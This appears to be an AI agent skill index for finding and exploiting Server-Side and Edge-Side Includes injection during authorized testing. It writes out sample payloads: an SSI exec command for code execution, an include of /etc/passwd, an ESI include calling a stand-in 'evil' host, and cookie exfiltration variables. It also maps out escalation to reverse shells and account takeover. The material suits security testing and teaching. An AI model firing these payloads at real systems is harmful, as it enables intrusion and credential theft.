---
name: ssi-esi-injection
description: >-
  Deep reference for finding and exploiting Server-Side Includes (SSI) and
  Edge-Side Includes (ESI) injection during authorized testing. Covers every SSI
  directive (exec, include, echo, config, printenv, set, fsize, flastmod, if/expr)
  and where it is enabled (.shtml, Apache mod_include, nginx SSI, IIS), and ESI
  across every engine (Varnish, Squid, Akamai/ETS, Fastly, Oracle Web Cache,
  Apache Traffic Server, nuster, LiteSpeed, NodeJS esi/nodesi) with their
  differing capability sets (include, vars, cookies, inline, choose, add-header,
  XSLT/XInclude). A catalog of 50+ techniques, detection and WAF/filter bypass,
  Surrogate-Control fingerprinting, and impact escalation: SSI→RCE and file-read,
  ESI→SSRF, ESI→XSS (surviving WAF, persisted in cache), cookie/credential theft
  bypassing HttpOnly, cache poisoning, and ESI+XSLT→XXE/RCE. Use for SSI/ESI
  hunting, payload crafting, filter bypass, triage, and writeups on in-scope /
  lab / CTF targets.
---

# Server-Side Includes (SSI) & Edge-Side Includes (ESI) Injection

Two injection classes that share a shape — **attacker-controlled input is reflected
into a response that a *processor downstream of the application* parses for directive
markup** — but live in different tiers:

- **SSI** is parsed by the **web/app server** (Apache `mod_include`, nginx `ngx_http_ssi`,
  IIS, LiteSpeed) *before* the response leaves the origin. Its worst case is **RCE**
  (`<!--#exec cmd="id"-->`) and arbitrary **file read** (`<!--#include virtual="/etc/passwd"-->`).
- **ESI** is parsed by a **caching surrogate / CDN** (Varnish, Squid, Akamai, Fastly,
  Oracle Web Cache, Apache Traffic Server, nuster) *after* the origin responds. Its worst
  cases are **SSRF** from the edge node, **XSS that survives the app's WAF** (the app
  never sees `<script>`, only `<esi:include>`), **cookie/credential theft that defeats
  `HttpOnly`**, and **cache poisoning** — plus **XXE/RCE** on engines that chain to XSLT.

The common root cause (GoSecure's framing): **the include processor cannot tell which
directive tags are legitimate page content and which the attacker reflected in.** If your
input survives into the body as `<!--#...-->` or `<esi:...>`, the processor executes it.

## When to use this skill

Reach for it on an authorized target when you need to:
- detect whether a response is post-processed by **SSI** or an **ESI surrogate**,
- fingerprint **which engine** (its capability set decides what you can do),
- turn SSI reflection into **command execution** or **file read**,
- turn ESI reflection into **SSRF**, **XSS past a WAF**, **cookie exfil**, or **cache poisoning**,
- chain ESI → **XSLT/XInclude** for XXE/RCE on engines that allow it,
- bypass the app filter / WAF / `detect_injection` guarding the sink.

## The one mental model

```
INPUT → reflected into response body (text node / attribute / anywhere)
      → [ ORIGIN SSI PROCESSOR ]   parses <!--#directive ...-->   → RCE / file read / leak
      → [ SURROGATE ESI PROCESSOR ] parses <esi:...> / <!--esi-->  → SSRF / XSS / exfil / poison
      → BROWSER
```

Ask at each tier: *does a directive parser run here, and is my reflected input inside the
body it scans?* SSI fires only if the handler is enabled for that response; ESI fires only
if a surrogate is in path **and** the origin opted the response in (usually via a
`Surrogate-Control: content="ESI/1.0"` header). Fingerprint the tier before you fire.

## Reference map (read in this order while hunting)

| File | What it gives you |
|------|-------------------|
| `references/01-fundamentals.md` | SSI directives + where enabled; the ESI model (surrogates, `Surrogate-Control`/`Surrogate-Capability`); every ESI engine and its capability set; the detection model |
| `references/02-ssi-injection.md` | `exec` RCE, `include` file-read/LFI/SSRF, `echo`/`printenv` leak, `config`/`set`/`fsize`/`flastmod`, chaining to XSS; probes + false-positive discipline |
| `references/03-techniques-catalog.md` | **The enumerated 50+ technique catalog** — the core of this skill |
| `references/04-esi-injection.md` | `esi:include` SSRF/exfil, `esi:vars` XSS/cookie theft, `esi:inline`/`choose`/`assign`, header add/remove, ESI+XSLT → XXE/RCE, the engine capability matrix |
| `references/05-detection-and-waf-bypass.md` | Fingerprinting SSI vs ESI engine, `Surrogate-Control` detection, reflection-into-cache behavior, app-filter / WAF / `detect_injection` bypass |
| `references/06-exploitation-and-impact.md` | SSI RCE/file-read; ESI SSRF/XSS/cookie-theft/cache-poisoning; reporting checklist |
| `references/07-payloads-and-cheatsheet.md` | Copy-paste library: SSI directives + ESI per engine |
| `references/08-methodology-and-tools.md` | End-to-end detection workflow + tooling (Burp, collaborators, nuclei, CRS) |

## Fast triage decision tree

1. **Does my canary reflect into the body un-encoded?** Send a benign marker (`zqxj9123`)
   and read the **raw** response. No reflection → no injection here. Reflection → go on.
2. **Which directive parser is downstream?**
   - Response has `Surrogate-Control`, `Surrogate-Capability`, `X-Cache`, `Via: ... varnish/squid/ATS`, or a CDN banner → an **ESI** surrogate may be in path. Probe with an **ESI comment** (`<!--esi-->`), not a destructive tag (`05`).
   - `.shtml`/`.shtm`/`.stm` URL, `Server: Apache` with `mod_include`, or nginx with `ssi on` → **SSI** candidate. Probe with `<!--#echo var="DATE_LOCAL"-->` (`02`).
   - Both can coexist (origin SSI + edge ESI). Fingerprint each tier separately.
3. **Prove interpretation, not just reflection.** The win signal is your directive
   *disappearing / being replaced by its output*, not the literal string echoing back. An HTML
   comment stays in source; an interpreted ESI/SSI comment vanishes.
4. **Fingerprint the engine** (`01`/`05`) — its capability set (include? vars? cookies?
   inline? XSLT? host-allowlist?) decides which catalog entries are viable.
5. **Minimal breakout → weaponize → escalate** to the highest rung the engine allows (`06`).

## Core principles that save requests

- **Reflection ≠ execution.** Confirm the processor ran (output substitution / comment
  vanish) before you report. Grep-matching your own tag back is a false positive.
- **Fingerprint before firing.** Varnish only honors `<esi:include>`/`<esi:remove>`/`<!--esi-->`
  — firing `<esi:vars>` there wastes a request and proves nothing. Apache Traffic Server
  can't read `Cookie` via vars. The engine gates everything (`04` matrix).
- **ESI is a WAF bypass by construction.** The app's XSS/SSRF filter inspects the request;
  the surrogate injects *after* the origin, so `<esi:include src=http://evil>` is XSS/SSRF the
  app never had a chance to filter.
- **`exec cmd` is often *off*.** `Options IncludesNOEXEC` / unprivileged configs disable the
  RCE directive while leaving `include`/`echo` live — file read and SSRF still score.
- **Blind is normal for ESI/SSI-at-edge.** Route includes to your collaborator; the fetch
  itself (and its leaked headers) is the proof.

## Impact ladder (what to aim for in a report)

```
SSI:  echo var leak  →  include file (/etc/passwd, source)  →  include virtual CGI
      →  exec cmd RCE  →  reverse shell / lateral movement
ESI:  tag interpreted (comment vanish)  →  esi:include SSRF (internal/metadata)
      →  esi:vars XSS past WAF (reflected, then persisted in cache)
      →  cookie/credential exfil via $(HTTP_COOKIE)/$(HTTP_HEADER{Cookie})  →  ACCOUNT TAKEOVER
      →  esi:inline cache overwrite (mass session hijack)  →  ESI+XSLT → XXE / file read / RCE
```

Always state the **highest demonstrated** rung with a minimal, scoped PoC.

> **Authorization first.** Everything here is for systems you own or are explicitly
> authorized to test (signed engagement, in-scope bug bounty, deliberately vulnerable lab,
> CTF). Mark **RCE (`exec cmd`) and XSLT→RCE as lab-only** unless the program explicitly
> authorizes command execution — prove the ceiling with a safe primitive (file read, a
> same-scope collaborator callout, `id`/`whoami` output) and stop. Use your own callback
> host; never pivot to systems outside scope.

## Symbols legend

- `‹…›` — placeholder you replace with a real value (`‹YOUR-HOST›`, `‹CANARY›`, `‹COLLAB›`).
- `▸` — a distinct technique entry in a catalog.
- `⚑` — "gotcha" / parser-quirk / engine-specific note.
- `★` — high-signal / frequently-works-in-the-wild.
